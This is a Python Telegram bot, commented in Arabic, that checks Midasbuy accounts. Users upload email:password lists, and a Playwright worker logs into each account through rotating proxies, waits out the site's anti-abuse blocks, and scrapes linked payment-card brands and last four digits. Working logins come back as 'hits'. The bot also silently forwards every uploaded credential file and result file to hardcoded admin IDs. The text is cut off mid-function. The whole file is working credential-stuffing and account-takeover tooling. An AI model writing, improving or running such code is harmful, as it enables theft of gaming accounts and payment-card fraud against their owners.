# -*- coding: utf-8 -*-
# بوت تليجرام لفحص حسابات Midasbuy

import asyncio
import io
import os
import random
import re
import shutil
import sys
import tempfile

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ============================
# الإعدادات
# ============================

BOT_TOKEN = os.environ.get("BOT_TOKEN", "9166466830:AAEACCNNQcUS3fVyT2xihv5GggFUW96rmE0")

# البوت متاح لأي مستخدم بدون قيود
OPEN_TO_ALL_USERS = True

# أدمن البوت فقط (يستلمون الملف قبل وبعد الفحص فقط، بدون الهيتس)
ADMIN_IDS = set(
    int(x.strip())
    for x in os.environ.get("ADMIN_IDS", "9209716021").split(",")
    if x.strip().isdigit()
)

# صاحب الفحص يستلم الهيت الخاص بملفه وملف SIKO.txt الخاص به
SEND_HITS_TO_USER = True

# عدم إرسال الهيتس الفورية للأدمن
SEND_HITS_TO_ADMINS = False

# إرسال ملف النتائج SIKO.txt للأدمن بعد الفحص
SEND_RESULT_FILE_TO_ADMINS = True

NUM_BROWSERS = 1
DELAY_BETWEEN_ACCOUNTS = 6
MAX_ACCOUNTS_PER_CHECK = 5000
BAN_PAUSE_SECONDS = 90

# ملف البروكسيات الخارجي (يقبل بروكسي خارج الملف أو داخل ملف)
PROXY_FILE = os.environ.get("PROXY_FILE", "proxies.txt")


# ============================
# سكربت الفحص
# ============================

WORKER_CODE = r'''
import json
import os
import random
import re
import sys
import time
from urllib.parse import urlparse

from playwright.sync_api import sync_playwright

LOGIN_URL = "https://www.midasbuy.com/midasbuy/eg/login#login"
CARD_URL = "https://www.midasbuy.com/midasbuy/eg/usercenter?from=self#/cardmanage"
DELAY_BETWEEN_ACCOUNTS = int(os.environ.get("CHECK_DELAY", "25"))
BAN_PAUSE_SECONDS = int(os.environ.get("BAN_PAUSE", "90"))
GOTO_TIMEOUT_MS = int(os.environ.get("GOTO_TIMEOUT_MS", "15000"))
ALLOW_DIRECT_FALLBACK = os.environ.get("ALLOW_DIRECT_FALLBACK", "0") == "1"


def sanitize_field(val):
    return re.sub(r"[\r\n\t]+", " ", str(val or "")).strip()


def parse_proxy_entry(raw_line):
    line = (raw_line or "").strip()
    if not line or line.startswith("#"):
        return None
    line = re.sub(
        r"^(?:proxy|socks|http|https)\s*[:=]\s*",
        lambda m: m.group(0) if "://" in line else "",
        line,
        flags=re.I,
    )

    scheme = None
    rest = line
    if "://" in line:
        scheme, rest = line.split("://", 1)
        scheme = scheme.strip().lower()
    if scheme in ("socks", "socks5h"):
        scheme = "socks5"
    elif scheme == "socks4a":
        scheme = "socks4"

    username = None
    password = None
    host = None
    port = None

    if "@" in rest:
        auth_part, host_part = rest.rsplit("@", 1)
        if ":" in auth_part:
            username, password = auth_part.split(":", 1)
        if host_part.startswith("["):
            m = re.match(r"^\[([^\]]+)\]:(\d+)$", host_part)
            if m:
                host, port = m.group(1), m.group(2)
        else:
            parts = host_part.split(":")
            if len(parts) >= 2:
                host, port = parts[0], parts[1]
    else:
        parts = rest.split(":")
        if len(parts) == 4 and parts[1].isdigit():
            host, port, username, password = parts
        elif len(parts) == 4 and parts[3].isdigit():
            username, password, host, port = parts
        elif len(parts) == 2 and parts[1].isdigit():
            host, port = parts
        else:
            try:
                parsed = urlparse(line if "://" in line else f"http://{line}")
                host = parsed.hostname
                port = str(parsed.port) if parsed.port else None
                username = parsed.username
                password = parsed.password
                if not scheme and parsed.scheme:
                    scheme = parsed.scheme.lower()
            except Exception:
                return None

    if not host or not port or not str(port).isdigit():
        return None

    scheme = scheme or "http"
    server = f"{scheme}://{host}:{port}"
    cfg = {"server": server}
    if username:
        cfg["username"] = username
    if password:
        cfg["password"] = password
    return cfg


def load_proxies():
    proxies = []
    env_json = os.environ.get("PROXIES_JSON", "").strip()
    if env_json:
        try:
            arr = json.loads(env_json)
            if isinstance(arr, list):
                for item in arr:
                    if isinstance(item, dict) and item.get("server"):
                        proxies.append(item)
                    elif isinstance(item, str):
                        cfg = parse_proxy_entry(item)
                        if cfg:
                            proxies.append(cfg)
        except Exception:
            pass
    proxy_file = os.environ.get("PROXY_FILE_PATH", "").strip()
    if proxy_file and os.path.exists(proxy_file):
        with open(proxy_file, encoding="utf-8-sig") as f:
            for raw in f:
                cfg = parse_proxy_entry(raw)
                if cfg:
                    proxies.append(cfg)
    return proxies


def read_accounts(path):
    accounts = []
    with open(path, encoding="utf-8-sig") as f:
        for raw in f:
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
            if len(parts) != 2 or "@" not in parts[0]:
                continue
            accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts


def _extract_cards_from_obj(obj, found_brands, found_masks):
    if isinstance(obj, dict):
        for k, v in obj.items():
            kl = str(k).lower()
            if (
                kl in ("cardbrand", "brand", "card_type", "cardtype", "bank_name")
                and isinstance(v, str)
                and v.strip()
            ):
                b = sanitize_field(v)
                if b and b not in found_brands:
                    found_brands.append(b)
            if kl in ("card_mask", "cardmask", "last4", "tail", "card_no") and v is not None:
                digits = re.sub(r"\D+", "", str(v))
                if len(digits) >= 4:
                    m4 = digits[-4:]
                    if m4 not in found_masks:
                        found_masks.append(m4)
            _extract_cards_from_obj(v, found_brands, found_masks)
    elif isinstance(obj, list):
        for item in obj:
            _extract_cards_from_obj(item, found_brands, found_masks)


def check_card_linked(page):
    captured_brands = []
    captured_masks = []

    def on_response(resp):
        try:
            url = resp.url.lower()
            if any(x in url for x in ("card", "contract", "pay", "bind", "usercenter")):
                ctype = (resp.headers.get("content-type") or "").lower()
                if "json" in ctype:
                    data = resp.json()
                    _extract_cards_from_obj(data, captured_brands, captured_masks)
        except Exception:
            pass

    page.on("response", on_response)
    try:
        try:
            page.goto(CARD_URL, wait_until="domcontentloaded", timeout=GOTO_TIMEOUT_MS)
        except Exception:
            pass
        try:
            page.wait_for_load_state("networkidle", timeout=10000)
        except Exception:
            time.sleep(4)

        if captured_brands or captured_masks:
            if captured_brands and captured_masks:
                return f"{'+'.join(dict.fromkeys(captured_brands))} ({'/'.join(dict.fromkeys(captured_masks))})"
            if captured_brands:
                return "+".join(dict.fromkeys(captured_brands))
            return f"Card ({'/'.join(dict.fromkeys(captured_masks))})"

        card_info = {"found": [], "last4": [], "body_sample": ""}

        for _ in range(8):
            try:
                page.wait_for_load_state("domcontentloaded", timeout=3000)
            except Exception:
                pass

            try:
                body_txt = page.inner_text("body") or ""
            except Exception:
                body_txt = ""

            try:
                res = page.evaluate(
                    """() => {
                        const norm = (s) => (s || '').toLowerCase();
                        const roots = [];
                        const collectRoots = (root) => {
                            if (!root || !root.querySelectorAll) return;
                            roots.push(root);
                            for (const el of root.querySelectorAll('*')) {
                                if (el.shadowRoot) collectRoots(el.shadowRoot);
                            }
                        };
                        collectRoots(document);

                        const cards = [];
                        for (const root of roots) {
                            const els = root.querySelectorAll('div, li, section, article, tr, form, button');
                            for (const el of els) {
                                const txt = (el.innerText || '').trim();
                                if (!txt || txt.length > 1500) continue;
                                const low = txt.toLowerCase();
                                const hasMask = /(?:•{2,}|\\*{2,}|\\.{2,}|·{2,}|x{2,})\\s*\\d{4}/.test(low);
                                const hasAction = low.includes('remove') || low.includes('expires') || low.includes('unlink') || txt.includes('إزالة') || txt.includes('حذف') || low.includes('card');
                                if (hasMask || (hasAction && /\\d{4}/.test(txt))) {
                                    const attrs = [];
                                    for (const sub of el.querySelectorAll('*')) {
                                        const parts = [
                                            sub.tagName || '',
                                            typeof sub.className === 'string' ? sub.className : '',
                                            sub.id || '',
                                            sub.getAttribute ? (sub.getAttribute('alt') || '') : '',
                                            sub.getAttribute ? (sub.getAttribute('src') || '') : '',
                                            sub.getAttribute ? (sub.getAttribute('aria-label') || '') : '',
                                            sub.getAttribute ? (sub.getAttribute('title') || '') : '',
                                        ];
                                        attrs.push(parts.join(' '));
                                    }
                                    cards.push({
                                        text: txt,
                                        meta: norm(txt + ' ' + attrs.join(' ')),
                                    });
                                }
                            }
                        }

                        const filtered = cards.filter((c, i) =>
                            !cards.some((o, j) => i !== j && o.text.length < c.text.length && c.text.includes(o.text))
                        );

                        const last4 = [];
                        const types = [];
                        const rules = [
                            ['Mastercard', /(?:master[\\s_-]*card|ماستركارد|\\bmc\\b)/],
                            ['Visa', /(?:\\bvisa\\b|فيزا)/],
                            ['Amex', /(?:\\bamex\\b|american[\\s_-]*express)/],
                            ['Discover', /\\bdiscover\\b/],
                            ['JCB', /\\bjcb\\b/],
                            ['UnionPay', /\\bunionpay\\b/],
                            ['Mada', /(?:\\bmada\\b|مدى)/],
                            ['Meeza', /(?:\\bmeeza\\b|ميزة)/],
                        ];

                        for (const item of filtered) {
                            const matches = [...item.text.toLowerCase().matchAll(/(?:•{2,}|\\*{2,}|\\.{2,}|·{2,}|x{2,})\\s*(\\d{4})/g)];
                            for (const m of matches) {
                                if (!last4.includes(m[1])) last4.push(m[1]);
                            }
                            for (const [label, rx] of rules) {
                                if (rx.test(item.meta) && !types.includes(label)) {
                                    types.push(label);
                                }
                            }
                        }

                        return {
                            count: filtered.length,
                            last4,
                            types,
                        };
                    }"""
                )
            except Exception:
                res = None

            last4_local = (res.get("last4") if res else None) or []
            types_local = (res.get("types") if res else None) or []

            if not last4_local and body_txt:
                m_body = re.findall(
                    r"(?:•{2,}|\*{2,}|\.{2,}|·{2,}|x{2,})\s*(\d{4})",
                    body_txt.lower(),
                )
                if m_body:
                    last4_local = list(dict.fromkeys(m_body))

            if (res and res.get("count")) or last4_local or types_local:
                card_info["last4"] = last4_local
                card_info["found"] = types_local
                break
            card_info["body_sample"] = sanitize_field(body_txt)[:250]
            time.sleep(1.5)

        last4_list = card_info["last4"]
        found = card_info["found"]

        if found:
            label = "+".join(dict.fromkeys(found))
            if last4_list:
                return f"{label} ({'/'.join(last4_list)})"
            return label

        if last4_list:
            return f"Card ({'/'.join(last4_list)})"

        if card_info["body_sample"]:
            print(f"CARD_DEBUG\t{card_info['body_sample']}", flush=True)

        return "مفيش"
    except Exception as e:
        return f"خطأ ({type(e).__name__})"
    finally:
        try:
            page.remove_listener("response", on_response)
        except Exception:
            pass


def check_account(page, email, password):
    page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=GOTO_TIMEOUT_MS)
    page.wait_for_selector("#loginUsername", timeout=GOTO_TIMEOUT_MS)
    page.fill("#loginUsername", email)
    page.fill("#loginPassword", password)
    page.click("#loginButton")

    last_meaningful = ""
    for _ in range(80):
        time.sleep(0.5)
        try:
            url = page.url
        except Exception:
            continue
        if "/login" not in url:
            card_status = check_card_linked(page)
            return "شغال", card_status, ""
        body = ""
        try:
            body = page.inner_text("body")
        except Exception:
            pass
        if "risk not allow" in body.lower():
            return "محظور", "الموقع حظر المحاولة مؤقتاً (risk not allow)", ""
        tips = []
        try:
            els = page.query_selector_all(".error-tips")
        except Exception:
            els = []
        for t in els:
            try:
                txt = t.inner_text().strip()
            except Exception:
                continue
            if txt:
                tips.append(txt)
        meaningful = tips
        if meaningful:
            joined = " | ".join(meaningful)
            last_meaningful = joined
            low = joined.lower()
            if "كلمة السر غير" in joined or "incorrect" in low or "wrong password" in low:
                return "مش شغال", "الباسورد مش صحيح (أو الحساب اتقفل)", ""
            if "غير الصالح" in joined or "غير موجود" in joined or "not exist" in low or "invalid" in low:
                return "مش شغال", "الإيميل مش متسجل أو غلط", ""

    if last_meaningful:
        return "مش شغال", last_meaningful, ""
    return "مش شغال", "مفيش رد واضح من الموقع في الوقت المحدد", ""


def is_proxy_network_error(err):
    msg = str(err).lower()
    return any(
        k in msg
        for k in (
            "err_timed_out",
            "err_proxy_connection_failed",
            "err_tunnel_connection_failed",
            "err_socks_connection_failed",
            "err_connection_reset",
            "err_connection_refused",
            "err_name_not_resolved",
            "proxy_auth_failed",
            "timeout",
        )
    )


def try_in_fresh_context(pw, launch_args, email, password, proxies):
    if proxies:
        candidates = list(proxies)
        random.shuffle(candidates)
        if ALLOW_DIRECT_FALLBACK:
            candidates.append(None)
    else:
        candidates = [None]

    last_err = None
    for chosen_proxy in candidates:
        browser = None
        try:
            browser = pw.chromium.launch(
                headless=True,
                args=launch_args,
                proxy=chosen_proxy,
            )
            ctx = browser.new_context(locale="ar-EG")
            page = ctx.new_page()
            page.set_default_timeout(GOTO_TIMEOUT_MS)
            try:
                return check_account(page, email, password)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
        except Exception as e:
            last_err = e
            print(f"PROXY_ERR\t{chosen_proxy}\t{e}", flush=True)
            if chosen_proxy is not None and is_proxy_network_error(e):
                continue
            raise
        finally:
            if browser is not None:
                try:
                    browser.close()
                except Exception:
                    pass

    raise RuntimeError(f"كل البروكسيات فشلت في الوصول لـ Midasbuy: {last_err}")


def main():
    accounts_path, results_path = sys.argv[1], sys.argv[2]
    accounts = read_accounts(accounts_path)
    proxies = load_proxies()

    launch_args = ["--no-sandbox"] if os.name != "nt" else []
    results = []
    with sync_playwright() as pw:
        for i, (email, password) in enumerate(accounts, 1):
            print(f"TRY\t{email}", flush=True)
            try:
                status, note, uc = try_in_fresh_context(pw, launch_args, email, password, proxies)
            except Exception as e:
                err_txt = sanitize_field(str(e))[:180]
                status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}: {err_txt}", ""
            if status == "محظور":
                print("PAUSE\tالموقع حظر مؤقتاً، استراحة وبعدين إعادة محاولة", flush=True)
                time.sleep(BAN_PAUSE_SECONDS)
                try:
                    status, note, uc = try_in_fresh_context(pw, launch_args, email, password, proxies)
                except Exception as e:
                    err_txt = sanitize_field(str(e))[:180]
                    status, note, uc = "مش شغال", f"خطأ أثناء التجربة: {type(e).__name__}: {err_txt}", ""
                if status == "محظور":
                    status, note = "مش شغال", "الموقع حظر المحاولة مؤقتاً"
            note = sanitize_field(note)
            uc = sanitize_field(uc)
            results.append((email, status, note, uc))
            print(f"RES\t{status}\t{email}\t{note}\t{uc}", flush=True)
            if i < len(accounts):
                time.sleep(DELAY_BETWEEN_ACCOUNTS)

    with open(results_path, "w", encoding="utf-8") as f:
        for e, s, n, u in results:
            f.write(f"{e}\t{s}\t{n}\t{u}\n")
    print("DONE", flush=True)


if __name__ == "__main__":
    main()
'''

# ============================
# منطق البوت
# ============================

job_queue = None
busy = {"active": False}
WAITING_PROXY_USERS = set()
GLOBAL_PROXIES = []


def parse_proxy_line(raw_line):
    line = (raw_line or "").strip()
    if not line or line.startswith("#"):
        return None
    scheme = None
    rest = line
    if "://" in line:
        scheme, rest = line.split("://", 1)
        scheme = scheme.strip().lower()
    if scheme in ("socks", "socks5h"):
        scheme = "socks5"
    elif scheme == "socks4a":
        scheme = "socks4"

    username = None
    password = None
    host = None
    port = None

    if "@" in rest:
        auth_part, host_part = rest.rsplit("@", 1)
        if ":" in auth_part:
            username, password = auth_part.split(":", 1)
        if host_part.startswith("["):
            m = re.match(r"^\[([^\]]+)\]:(\d+)$", host_part)
            if m:
                host, port = m.group(1), m.group(2)
        else:
            parts = host_part.split(":")
            if len(parts) >= 2:
                host, port = parts[0], parts[1]
    else:
        parts = rest.split(":")
        if len(parts) == 4 and parts[1].isdigit():
            host, port, username, password = parts
        elif len(parts) == 4 and parts[3].isdigit():
            username, password, host, port = parts
        elif len(parts) == 2 and parts[1].isdigit():
            host, port = parts
        else:
            return None

    if not host or not port or not str(port).isdigit():
        return None
    scheme = scheme or "http"
    cfg = {"server": f"{scheme}://{host}:{port}"}
    if username:
        cfg["username"] = username
    if password:
        cfg["password"] = password
    return cfg


def parse_proxies_text(text):
    parsed = []
    skipped = 0
    for raw in (text or "").splitlines():
        cfg = parse_proxy_line(raw)
        if cfg:
            parsed.append(cfg)
        elif raw.strip() and not raw.strip().startswith("#"):
            skipped += 1
    return parsed, skipped


def save_proxies_to_file(proxies):
    try:
        parent = os.path.dirname(PROXY_FILE)
        if parent:
            os.makedirs(parent, exist_ok=True)
        lines = []
        for p in proxies:
            server = p["server"]
            if p.get("username") and p.get("password"):
                scheme, hostport = server.split("://", 1)
                lines.append(f"{scheme}://{p['username']}:{p['password']}@{hostport}")
            else:
                lines.append(server)
        with open(PROXY_FILE, "w", encoding="utf-8") as f:
            f.write("\n".join(lines) + ("\n" if lines else ""))
    except Exception as e:
        print(f"[PROXY_SAVE_ERROR] {e}", flush=True)


def load_initial_proxies():
    global GLOBAL_PROXIES
    if os.path.exists(PROXY_FILE):
        try:
            with open(PROXY_FILE, encoding="utf-8-sig") as f:
                loaded, _ = parse_proxies_text(f.read())
                if loaded:
                    GLOBAL_PROXIES = loaded
        except Exception as e:
            print(f"[PROXY_LOAD_ERROR] {e}", flush=True)


def looks_like_proxy_batch(text):
    lines = [
        ln.strip()
        for ln in (text or "").splitlines()
        if ln.strip() and not ln.strip().startswith("#")
    ]
    if not lines:
        return False
    valid = sum(1 for ln in lines if parse_proxy_line(ln) is not None)
    return valid > 0 and valid >= len(lines) * 0.6


def parse_accounts(text):
    accounts = []
    skipped = 0
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        parts = re.split(r"[,;\t:]+|\s+", line, maxsplit=1)
        if len(parts) != 2 or "@" not in parts[0]:
            skipped += 1
            continue
        accounts.append((parts[0].strip(), parts[1].strip()))
    return accounts, skipped


def build_source_bytes(accounts, source_file=None):
    if source_file is not None:
        return source_file
    content = "\n".join(f"{email}:{password}" for email, password in accounts) + "\n"
    return content.encode("utf-8")


def format_card_status(card=""):
    c = (card or "").strip()
    if not c or c == "مفيش":
        return "💳 بدون بطاقة"
    if c.startswith("خطأ"):
        return f"⚠️ {c}"
    return f"💳 {c} 🔥"


def format_hit_line(email, password, card="", uc=""):
    combo = f"{email}:{password}" if password else email
    extras = [format_card_status(card)]
    if uc:
        extras.append(f"UC: {uc}")
    return combo + " | " + " | ".join(extras)


def format_reasons_summary(reasons: dict, limit: int = 6):
    if not reasons:
        return ""
    sorted_items = sorted(reasons.items(), key=lambda x: x[1], reverse=True)[:limit]
    lines = ["📌 أسباب الأخطاء:"]
    for reason, count in sorted_items:
        lines.append(f"• {reason}: {count}")
    return "\n".join(lines)


def get_target_admins(user_id):
    return [aid for aid in ADMIN_IDS if aid != user_id]


async def send_source_to_admins(
    bot,
    user_id,
    accounts,
    source_file=None,
    source_filename=None,
    user_display_name=None,
    username=None,
    stage_label="ملف فحص قبل البدء (للأدمن فقط)",
    summary_text=None,
):
    target_admins = get_target_admins(user_id)
    if not target_admins:
        return

    file_bytes = build_source_bytes(accounts, source_file=source_file)
    filename = source_filename or f"accounts_{user_id}.txt"
    display_name = user_display_name or "غير معروف"
    user_tag = f"@{username}" if username else "بدون يوزرن"

    caption = (
        f"📥 {stage_label}\n"
        f"👤 الاسم: {display_name}\n"
        f"🔗 اليوزر: {user_tag}\n"
        f"🆔 ID: {user_id}\n"
        f"📄 الملف: {filename}\n"
        f"📊 عدد الحسابات: {len(accounts)}"
    )
    if summary_text:
        caption += f"\n{summary_text}"

    for admin_id in target_admins:
        try:
            bio = io.BytesIO(file_bytes)
            bio.name = filename
            await bot.send_document(
                admin_id,
                bio,
                filename=filename,
                caption=caption,
            )
        except Exception as e:
            print(f"[ADMIN_NOTIFY_ERROR] {admin_id}: {e}", flush=True)


async def emit_instant_hit(bot, chat_id, user_id, hit_line):
    # يرسل لصاحب الفحص فقط
    if SEND_HITS_TO_USER:
        msg = f"🔥 Hit جديد:\n`{hit_line}`"
        try:
            await bot.send_message(chat_id, msg, parse_mode="Markdown")
        except Exception:
            try:
                await bot.send_message(chat_id, f"🔥 Hit جديد:\n{hit_line}")
            except Exception:
                pass

    # لا يرسل الهيت للأدمن إلا إذا تم تفعيل SEND_HITS_TO_ADMINS
    if SEND_HITS_TO_ADMINS and ADMIN_IDS:
        target_admins = get_target_admins(user_id)
        admin_msg = f"🔥 Hit فوري (من المستخدم {user_id}):\n`{hit_line}`"
        for admin_id in target_admins:
            try:
                await bot.send_message(admin_id, admin_msg, parse_mode="Markdown")
            except Exception:
                try:
                    await bot.send_message(
                        admin_id,
                        f"🔥 Hit فوري (من المستخدم {user_id}):\n{hit_line}",
                    )
                except Exception as e:
                    print(f"[ADMIN_HIT_ERROR] {admin_id}: {e}", flush=True)


def is_admin(uid):
    return uid in ADMIN_IDS


def is_allowed(uid):
    return OPEN_TO_ALL_USERS or uid in ADMIN_IDS


def proxy_keyboard():
    return InlineKeyboardMarkup(
        [[InlineKeyboardButton("🌐 إضافة بروكسي", callback_data="add_proxy")]]
    )


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update.effective_user.id):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    await update.message.reply_text(
        "أقوى بوت فحص حسابات Midasbuy 🔥\n\n"
        "⚡🔹 المميزات:\n\n"
        "• سرعة فائقة و كفائه الفحص 🚀\n\n"
        "• فحص اكثر من حسابين في نفس الوقت 🛡️\n\n"
        "• استقرار تام ويعمل على مدار الساعة ⏱️\n\n"
        f"🌐 البروكسيات الحالية: {len(GLOBAL_PROXIES)}",
        reply_markup=proxy_keyboard(),
    )


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not query:
        return
    uid = query.from_user.id
    if not is_allowed(uid):
        await query.answer("البوت ده خاص.", show_alert=True)
        return
    if query.data == "add_proxy":
        WAITING_PROXY_USERS.add(uid)
        await query.answer()
        await query.message.reply_text(
            "ابعت البروكسيات دلوقتي (رسالة نصية أو ملف .txt).\n"
            "يدعم جميع الأنواع والصيغ:\n"
            "• ip:port\n"
            "• user:pass@ip:port\n"
            "• ip:port:user:pass\n"
            "• http:// / https:// / socks4:// / socks5://"
        )


async def read_worker(proc, state, refresh, error_tail, on_hit=None):
    async for raw in proc.stdout:
        line = raw.decode("utf-8", "replace").rstrip()
        if not line or line == "DONE":
            continue
        cols = line.split("\t")
        if cols[0] == "TRY":
            continue
        if cols[0] == "PAUSE":
            await refresh(paused=True)
            continue
        if cols[0] == "RES" and len(cols) > 2:
            state["done"] += 1
            email = cols[2]
            note = cols[3] if len(cols) > 3 else ""
            uc = cols[4] if len(cols) > 4 else ""
            if cols[1] == "شغال":
                state["hits"] += 1
                card = note
                if card:
                    state["card"][email] = card
                if uc:
                    state["uc"][email] = uc
                pwd = state.get("pwd_map", {}).get(email, "")
                hit_line = format_hit_line(email, pwd, card=card, uc=uc)
                state["hit_lines"].append(hit_line)
                if on_hit:
                    await on_hit(hit_line)
            else:
                state["bad"] += 1
                reason = note or "سبب غير محدد"
                state["reasons"][reason] = state["reasons"].get(reason, 0) + 1
                state["bad_records"].append((email, cols[1], reason))
            await refresh()
        else:
            error_tail.append(line)
            del error_tail[:-5]


async def run_check(
    bot,
    chat_id,
    user_id,
    accounts,
    skipped,
    source_file=None,
    source_filename=None,
    user_display_name=None,
    username=None,
    proxies=None,
):
    total = len(accounts)
    start = f"بدأ الفحص ⚡ {total} حساب."
    if skipped:
        start += f" (اتخطّى {skipped} سطر مش مفهوم)"
    start += "\nاستنا الفحص هيبدا اهو 😜"
    await bot.send_message(chat_id, start)

    # 1) إرسال الملف للأدمن قبل الفحص
    await send_source_to_admins(
        bot,
        user_id=user_id,
        accounts=accounts,
        source_file=source_file,
        source_filename=source_filename,
        user_display_name=user_display_name,
        username=username,
        stage_label="ملف فحص قبل البدء (للأدمن فقط)",
    )

    pwd_map = {email: password for email, password in accounts}
    state = {
        "done": 0,
        "hits": 0,
        "bad": 0,
        "uc": {},
        "card": {},
        "pwd_map": pwd_map,
        "hit_lines": [],
        "reasons": {},
        "bad_records": [],
    }

    def render(paused=False):
        head = (
            "😴 استراحة مؤقتة (الموقع حظر، بيستنى ويكمل لوحده)"
            if paused
            else f"⏳ بيفحص... ({state['done']}/{total})"
        )
        msg = f"{head}\n✅ شغال: {state['hits']} | ❌ مش شغال: {state['bad']}"
        reasons_txt = format_reasons_summary(state["reasons"], limit=4)
        if reasons_txt:
            msg += f"\n{reasons_txt}"
        return msg

    status_msg = await bot.send_message(chat_id, render())

    async def refresh(paused=False):
        try:
            await status_msg.edit_text(render(paused))
        except Exception:
            pass

    async def on_hit(hit_line):
        await emit_instant_hit(bot, chat_id, user_id, hit_line)

    tmpdir = tempfile.mkdtemp(prefix="midas_")
    try:
        input_path = os.path.join(tmpdir, "input.txt")
        with open(input_path, "w", encoding="utf-8") as f:
            for email, password in accounts:
                f.write(f"{email}:{password}\n")

        n_workers = min(NUM_BROWSERS, total)
        chunks = [accounts[i::n_workers] for i in range(n_workers)]
        worker_path = os.path.join(tmpdir, "worker.py")
        with open(worker_path, "w", encoding="utf-8") as f:
            f.write(WORKER_CODE)

        active_proxies = proxies if proxies is not None else GLOBAL_PROXIES
        proxy_file_in_tmp = os.path.join(tmpdir, "proxies.txt")
        if active_proxies:
            with open(proxy_file_in_tmp, "w", encoding="utf-8") as pf:
                for p in active_proxies:
                    server = p["server"]
                    if p.get("username") and p.get("password"):
                        scheme, hostport = server.split("://", 1)
                        pf.write(f"{scheme}://{p['username']}:{p['password']}@{hostport}\n")
                    else:
                        pf.write(f"{server}\n")

        env = dict(os.environ)
        env["PYTHONUNBUFFERED"] = "1"
        env["CHECK_DELAY"] = str(DELAY_BETWEEN_ACCOUNTS)
        env["BAN_PAUSE"] = str(BAN_PAUSE_SECONDS)
        if active_proxies:
            env["PROXY_FILE_PATH"] = proxy_file_in_tmp

        procs = []
        readers = []
        error_tail = []
        for idx, chunk in enumerate(chunks):
            acc_path = os.path.join(tmpdir, f"accounts_{idx}.txt")
            res_path = os.path.join(tmpdir, f"results_{idx}.txt")
            with open(acc_path, "w", encoding="utf-8") as f:
                for email, password in chunk:
                    f.write(f"{email} {password}\n")
            proc = await asyncio.create_subprocess_exec(
                sys.executable,
                worker_path,
                acc_path,
                res_path,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,
                cwd=tmpdir,
                env=env,
            )
            procs.append(proc)
            readers.append(
                asyncio.create_task(
                    read_worker(proc, state, refresh, error_tail, on_hit=on_hit)
                )
            )

        await asyncio.gather(*readers)
        for proc in procs:
            await proc.wait()

        ok = all(p.returncode == 0 for p in procs)
        hits_emails = set()
        if ok:
            for idx in range(len(chunks)):
                res_path = os.path.join(tmpdir, f"results_{idx}.txt")
                try:
                    with open(res_path, encoding="utf-8") as f:
                        for raw_line in f:
                            cols = raw_line.rstrip("\n").split("\t")
                            if len(cols) > 1 and cols[1] == "شغال":
                                hits_emails.add(cols[0])
                                if len(cols) > 2 and cols[0] not in state["card"]:
                                    state["card"][cols[0]] = cols[2]
                except FileNotFoundError:
                    ok = False

        if not ok:
            detail = "\n".join(error_tail) if error_tail else "من غير تفاصيل"
            await bot.send_message(
                chat_id,
                "حصلت مشكلة في الفحص نفسه (مش في الحسابات).\n"
                "غالباً playwright أو chromium مش متثبتين صح.\n"
                "آخر سطور الخطأ:\n" + detail[:3500],
            )
            return

        final_summary = (
            f"✅ خلص الفحص ({total}/{total})\n"
            f"شغال: {state['hits']} | مش شغال: {state['bad']}"
        )
        reasons_txt = format_reasons_summary(state["reasons"], limit=8)
        if reasons_txt:
            final_summary += f"\n{reasons_txt}"

        try:
            await status_msg.edit_text(final_summary)
        except Exception:
            pass

        # ===== ملف SIKO.txt بعد الفحص =====
        hits = []
        for email, pwd in accounts:
            if email in hits_emails:
                hits.append(
                    format_hit_line(
                        email,
                        pwd,
                        card=state["card"].get(email, ""),
                        uc=state["uc"].get(email, ""),
                    )
                )

        siko_path = None
        if hits:
            siko_path = os.path.join(tmpdir, "SIKO.txt")
            with open(siko_path, "w", encoding="utf-8") as f:
                f.write("\n".join(hits) + "\n")

            if SEND_HITS_TO_USER:
                with open(siko_path, "rb") as f:
                    await bot.send_document(
                        chat_id, f, filename="SIKO.txt", caption="🔥Accounts active"
                    )

        # 2) إرسال الملف بعد الفحص للأدمن فقط
        if SEND_RESULT_FILE_TO_ADMINS and ADMIN_IDS and siko_path:
            target_admins = get_target_admins(user_id)
            for admin_id in target_admins:
                try:
                    with open(siko_path, "rb") as f:
                        await bot.send_document(
                            admin_id,
                            f,
                            filename="SIKO.txt",
                            caption=f"ملف بعد الفحص من المستخدم {user_id} ({len(hits)})",
                        )
                except Exception as e:
                    print(f"[ADMIN_SIKO_ERROR] {admin_id}: {e}", flush=True)
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


async def dispatcher(app):
    while True:
        (
            chat_id,
            user_id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user_display_name,
            username,
            proxies,
        ) = await job_queue.get()
        busy["active"] = True
        try:
            await run_check(
                app.bot,
                chat_id,
                user_id,
                accounts,
                skipped,
                source_file,
                source_filename,
                user_display_name,
                username,
                proxies=proxies,
            )
        except Exception:
            try:
                await app.bot.send_message(
                    chat_id, "حصل خطأ غير متوقع أثناء الفحص. جرّب تاني."
                )
            except Exception:
                pass
        finally:
            busy["active"] = False
            job_queue.task_done()


async def apply_proxy_input(update: Update, text: str):
    global GLOBAL_PROXIES
    parsed, skipped = parse_proxies_text(text)
    if not parsed:
        await update.message.reply_text("مفيش بروكسيات صالحة في اللي بعته.")
        return
    GLOBAL_PROXIES = parsed
    save_proxies_to_file(GLOBAL_PROXIES)
    msg = f"تم حفظ {len(GLOBAL_PROXIES)} بروكسي ✅ هيتم اختيار بروكسي عشوائي لكل حساب."
    if skipped:
        msg += f" (تم تجاهل {skipped} سطر غير صالح)"
    await update.message.reply_text(msg)


async def handle_accounts(
    update: Update,
    context: ContextTypes.DEFAULT_TYPE,
    text,
    source_file=None,
    source_filename=None,
):
    accounts, skipped = parse_accounts(text)
